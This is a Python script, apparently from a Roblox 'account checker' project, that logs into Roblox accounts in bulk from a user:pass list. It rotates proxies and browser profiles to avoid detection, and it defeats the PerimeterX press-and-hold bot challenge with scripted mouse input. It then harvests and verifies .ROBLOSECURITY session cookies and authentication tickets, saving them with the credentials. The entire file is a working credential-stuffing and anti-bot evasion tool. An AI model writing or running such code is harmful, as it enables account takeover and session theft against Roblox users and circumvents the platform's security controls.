"""Login handler: real WebView2 login per account with a fresh profile
(fingerprint) and a rotating BR exit (IP), handling the PerimeterX
press-and-hold when it appears. Writes user:pass:cookie to login_ok_<stem>.txt.

Usage: python login_run.py <accounts_file> [count] [start_index]
"""
import json
import os
import random
import pathlib
import subprocess
import sys
import time

import requests
import websocket

HERE = pathlib.Path(r"C:/Users/ADMIN/Desktop/roblox-account-checker")
PY = sys.executable
PORT = 9231
TEMP = pathlib.Path(os.environ.get("TEMP", r"C:\Windows\Temp"))
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36")
TITLE = f"Roblox Signup (WebView2 host) :{PORT}"
_msg = 0
WS = None


def rpc(method, params=None, timeout=45):
    global _msg, WS
    _msg += 1
    WS.settimeout(timeout)
    WS.send(json.dumps({"id": _msg, "method": method, "params": params or {}}))
    while True:
        m = json.loads(WS.recv())
        if m.get("id") == _msg:
            if "error" in m:
                raise RuntimeError(m["error"].get("message", str(m["error"])))
            return m.get("result", {})


def ev(expr):
    r = rpc("Runtime.evaluate", {"expression": expr, "returnByValue": True, "awaitPromise": True})
    return r.get("result", {}).get("value")


def connect():
    global WS
    for _ in range(120):
        try:
            t = requests.get(f"http://127.0.0.1:{PORT}/json/list", timeout=3,
                             proxies={"http": None, "https": None}).json()
            page = next(x for x in t if x.get("type") == "page")
            WS = websocket.create_connection(page["webSocketDebuggerUrl"], timeout=15)
            return True
        except Exception:
            time.sleep(1)
    return False


def click(x, y):
    rpc("Input.dispatchMouseEvent", {"type": "mouseMoved", "x": x, "y": y})
    rpc("Input.dispatchMouseEvent", {"type": "mousePressed", "x": x, "y": y, "button": "left", "clickCount": 1})
    time.sleep(0.07)
    rpc("Input.dispatchMouseEvent", {"type": "mouseReleased", "x": x, "y": y, "button": "left", "clickCount": 1})


def click_login_button():
    btn = ev("""(() => {const c=[...document.querySelectorAll('button,[role=button],input[type=submit]')];
      const b=c.find(e=>/^\s*(log in|sign in|login)\s*$/i.test((e.innerText||e.value||'').trim()));
      if(!b) return null; const r=b.getBoundingClientRect();
      return {x:r.left+r.width/2,y:r.top+r.height/2};})()""")
    if btn:
        click(btn["x"], btn["y"])
        return True
    return False


def get_cookie():
    try:
        for c in rpc("Network.getAllCookies", {}).get("cookies", []):
            if c.get("name") == ".ROBLOSECURITY" and c.get("value"):
                return c["value"]
    except Exception:
        pass
    return None


def verify_cookie(ck):
    """A .ROBLOSECURITY cookie exists before the login finishes; only a 200 from
    users/authenticated proves the session is real."""
    try:
        r = requests.get("https://users.roblox.com/v1/users/authenticated",
                         headers={"Cookie": ".ROBLOSECURITY=" + ck, "User-Agent": UA},
                         timeout=20, proxies={"http": None, "https": None})
        return r.status_code == 200
    except Exception:
        return False


TICKET_JS = """(async () => {
  try {
    const r0 = await fetch('https://auth.roblox.com/v2/logout', {method:'POST', credentials:'include'});
    const csrf = r0.headers.get('x-csrf-token');
    if (!csrf) return 'no_csrf:' + r0.status;
    const r = await fetch('https://auth.roblox.com/v1/authentication-ticket', {
      method:'POST', credentials:'include',
      headers:{'content-type':'application/json','x-csrf-token':csrf,
               'rbxauthenticationnegotiation':'1'},
      body:'{}'});
    const t = r.headers.get('rbx-authentication-ticket');
    return t ? t : ('no_ticket:' + r.status);
  } catch (e) { return 'err:' + e; }
})()"""


def get_ticket(debug=False):
    """Mint the join ticket inside the logged-in browser session."""
    try:
        v = ev(TICKET_JS)
        if debug:
            print("    ticket raw:", str(v)[:120], flush=True)
        return v if v and not str(v).startswith(("no_", "err:")) else None
    except Exception as e:
        if debug:
            print("    ticket err:", type(e).__name__, flush=True)
        return None


def kill_host(host):
    try:
        subprocess.run(["taskkill", "/F", "/T", "/PID", str(host.pid)], capture_output=True)
    except Exception:
        pass
    subprocess.run(["taskkill", "/F", "/IM", "msedgewebview2.exe"], capture_output=True)


def _deep_hold_js():
    return """(() => {
      const all=[]; const walk=(root)=>{for(const el of root.querySelectorAll('*')){all.push(el);
        if(el.shadowRoot) walk(el.shadowRoot);}}; walk(document);
      const hit=all.find(e=>{const t=(e.innerText||'').trim().toLowerCase();
        const b=e.getBoundingClientRect(); return /press and hold/.test(t) && b.width>100 && b.height>25;});
      if(!hit) return null; const b=hit.getBoundingClientRect();
      return {x:b.left+b.width/2,y:b.top+b.height/2,w:b.width,h:b.height};})()"""


def _hold_present_js():
    return """(() => {const all=[]; const walk=(root)=>{for(const el of root.querySelectorAll('*')){all.push(el);
      if(el.shadowRoot) walk(el.shadowRoot);}}; walk(document);
      return all.some(e=>{const t=(e.innerText||'').trim().toLowerCase();
        const b=e.getBoundingClientRect(); return /press and hold/.test(t) && b.width>100;});})()"""


def cdp_hold():
    """Hold the PerimeterX button via CDP input, piercing shadow DOM."""
    r = ev(_deep_hold_js())
    if not r:
        return False
    x, y = r["x"], r["y"]
    rpc("Input.dispatchMouseEvent", {"type": "mouseMoved", "x": x, "y": y})
    rpc("Input.dispatchMouseEvent", {"type": "mousePressed", "x": x, "y": y,
                                     "button": "left", "clickCount": 1})
    t0 = time.time()
    while time.time() - t0 < 12:
        time.sleep(0.25)
        rpc("Input.dispatchMouseEvent", {"type": "mouseMoved",
                                         "x": x + random.randint(-1, 1),
                                         "y": y + random.randint(-1, 1)})
        if not ev(_hold_present_js()):
            break
    rpc("Input.dispatchMouseEvent", {"type": "mouseReleased", "x": x, "y": y,
                                     "button": "left", "clickCount": 1})
    return True


def is_hold():
    txt = (ev("document.body.innerText") or "").lower()
    return ("hold the button" in txt or "confirm you" in txt
            or bool(ev("!!document.querySelector('#px-captcha,iframe[title*=human],iframe[title*=Verification]')")))


def login(user, pwd, proxy, idx):
    profile = TEMP / f"wv2_login_{int(time.time())}_{idx}"
    profile.mkdir(parents=True, exist_ok=True)
    env = dict(os.environ)
    env.update({"WV2_PROFILE": str(profile), "WV2_PORT": str(PORT),
                "WV2_PROXY": proxy, "WV2_START_URL": "https://www.roblox.com/login",
                "WV2_TOPMOST": "1"})
    host = subprocess.Popen([PY, "-u", "webview2_host.py"], cwd=str(HERE), env=env,
                            stdout=open(HERE / "login_host.log", "a"), stderr=subprocess.STDOUT,
                            creationflags=subprocess.CREATE_NEW_PROCESS_GROUP)
    try:
        if not connect():
            return None, "no_cdp"
        rpc("Network.enable"); rpc("Page.enable")
        rpc("Emulation.setUserAgentOverride", {"userAgent": UA})
        rpc("Page.navigate", {"url": "https://www.roblox.com/login"})
        ok = False
        for _ in range(90):
            if ev("!!document.querySelector('#login-username')"):
                ok = True
                break
            time.sleep(1)
        if not ok:
            return None, "no_form"

        r = ev("""(() => {const u=document.querySelector('#login-username'), p=document.querySelector('#login-password');
          const ru=u.getBoundingClientRect(), rp=p.getBoundingClientRect();
          return {u:[ru.left+ru.width/2, ru.top+ru.height/2], p:[rp.left+rp.width/2, rp.top+rp.height/2]};})()""")
        click(*r["u"]); time.sleep(0.2)
        rpc("Input.insertText", {"text": user}); time.sleep(0.2)
        click(*r["p"]); time.sleep(0.2)
        rpc("Input.insertText", {"text": pwd}); time.sleep(0.3)
        if ev("((document.querySelector('#login-password')||{}).value||'').length") == 0:
            return None, "pass_not_typed"

        btn = ev("""(() => {const c=[...document.querySelectorAll('button,[role=button],input[type=submit]')];
          const b=c.find(e=>/^\\s*(log in|sign in|login)\\s*$/i.test((e.innerText||e.value||'').trim()));
          if(!b) return null; const r=b.getBoundingClientRect(); return {x:r.left+r.width/2,y:r.top+r.height/2};})()""")
        if not btn:
            return None, "no_button"
        click(btn["x"], btn["y"])

        holds = 0
        end = time.time() + 240
        seen_cookie = None
        while time.time() < end:
            ck = get_cookie()
            if ck:
                seen_cookie = ck
                if verify_cookie(ck):
                    tk = get_ticket(debug=True)
                    if tk:
                        return "TICKET::" + tk, "ticket_ok"
                    return ck, "ok"
            if is_hold():
                holds += 1
                print(f"    hold #{holds} present -> holding", flush=True)
                hh = subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass",
                                     "-File", str(HERE / "uia_hold_host.ps1"),
                                     "-Title", TITLE, "-HostPid", str(host.pid)],
                                    capture_output=True, text=True, timeout=90)
                txt = (hh.stdout or hh.stderr or "").strip().replace(chr(10), " ")[:110]
                print("    hold:", txt, flush=True)
                if "disappeared=True" in txt:
                    time.sleep(3)
                    if not get_cookie():
                        again = click_login_button()
                        print(f"    re-submit after hold: {again}", flush=True)
                        time.sleep(5)
                if holds >= 3:
                    break
                time.sleep(3)
                continue
            time.sleep(2)
        tk = get_ticket()
        if tk:
            return "TICKET::" + tk, "ticket_ok"
        if seen_cookie:
            return None, "cookie_unverified"
        return None, "no_cookie:" + str(ev("location.pathname"))
    finally:
        kill_host(host)
        time.sleep(2)


def main():
    src = pathlib.Path(sys.argv[1])
    count = int(sys.argv[2]) if len(sys.argv) > 2 else 5
    start = int(sys.argv[3]) if len(sys.argv) > 3 else 0
    rows = [l.strip() for l in src.read_text(encoding="utf-8").splitlines() if l.strip()]
    rows = rows[start:start + count]
    proxies = [l.strip() for l in (HERE / "proxy.txt").read_text(encoding="utf-8").splitlines()
               if "country-BR-" in l] or [l.strip() for l in
               (HERE / "proxy.txt").read_text(encoding="utf-8").splitlines() if l.strip()]
    out = HERE / f"login_ok_{src.stem}.txt"
    ok = bad = 0
    for i, line in enumerate(rows):
        user, pwd, _ = line.split(":", 2)
        proxy = proxies[i % len(proxies)]
        t0 = time.time()
        ck, stage = login(user, pwd, proxy, i)
        dt = int(time.time() - t0)
        print(f"{user[:16]:17s} {stage:18s} {dt}s", flush=True)
        if ck and str(ck).startswith("TICKET::"):
            with open(HERE / f"tickets_{src.stem}.jsonl", "a", encoding="utf-8") as f:
                f.write(json.dumps({"user": user, "pwd": pwd, "ticket": ck[8:]}) + "\n")
            ok += 1
        elif ck:
            with open(out, "a", encoding="utf-8") as f:
                f.write(f"{user}:{pwd}:{ck}\n")
            ok += 1
        else:
            bad += 1
    print(f"\nlogin done: ok={ok} fail={bad} -> {out.name}")


if __name__ == "__main__":
    main()
